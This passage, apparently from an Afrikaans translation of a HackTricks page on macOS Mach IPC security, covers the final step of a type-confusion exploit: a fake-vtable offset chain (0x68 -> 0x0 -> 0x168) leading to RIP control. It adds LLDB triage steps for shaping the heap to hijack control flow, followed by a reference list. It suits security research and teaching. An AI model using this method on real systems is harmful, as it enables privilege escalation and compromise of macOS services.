3. Skryf in die vervalste vtable die **oproepteiken by +0x168**, sodat die hanteerder na kode spring wat die aanvaller gekies het wanneer `[rax+0x168]` gedereferensieer word.

Konseptueel:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>LLDB-triage om die gadget vas te pen

1. **Stel ’n breekpunt op die hanteerder waar die fout voorkom** (of `mach_msg`/`dispatch_mig_server`) en veroorsaak die ineenstorting om die dispatch-ketting (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`) te bevestig.
2. Disassembleer in die ineenstortingsraam om die **offset van die indirekte oproepslot** (`call qword ptr [rax + 0x168]`) vas te stel.
3. Ondersoek registers/geheue om te verifieer waar `rdi` (basisobjek) en `rax` (vtable-wyser) vandaan kom en of die offsets hierbo met beheerde data bereikbaar is.
4. Gebruik die offsetkaart om die heap vir die **0x68 -> 0x0 -> 0x168**-ketting te vorm en die tipeverwarring in ’n betroubare beheer-vloei-kaping binne die Mach-diens om te skakel.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Mach-poorte – Darling-dokumentasie](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Kode-inspuiting op macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – dlopen-dylib-inspuiting in ’n afgeleë Mach-taak (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Moenie almal gelyk praat nie: Verhoogde voorregte op macOS deur audit token-nabootsing – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach-boodskapstrukture en -vlae)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (MIG-koppelvlak vir poortmanipulasie)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, poortbewerkings vir drade/take)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT Darwin XNU-handleiding](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Klankversperring 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Oor die kwesbaarheid wat processor_set_tasks() toegang tot kerngeheue gee – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (poortregte en interne werking)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
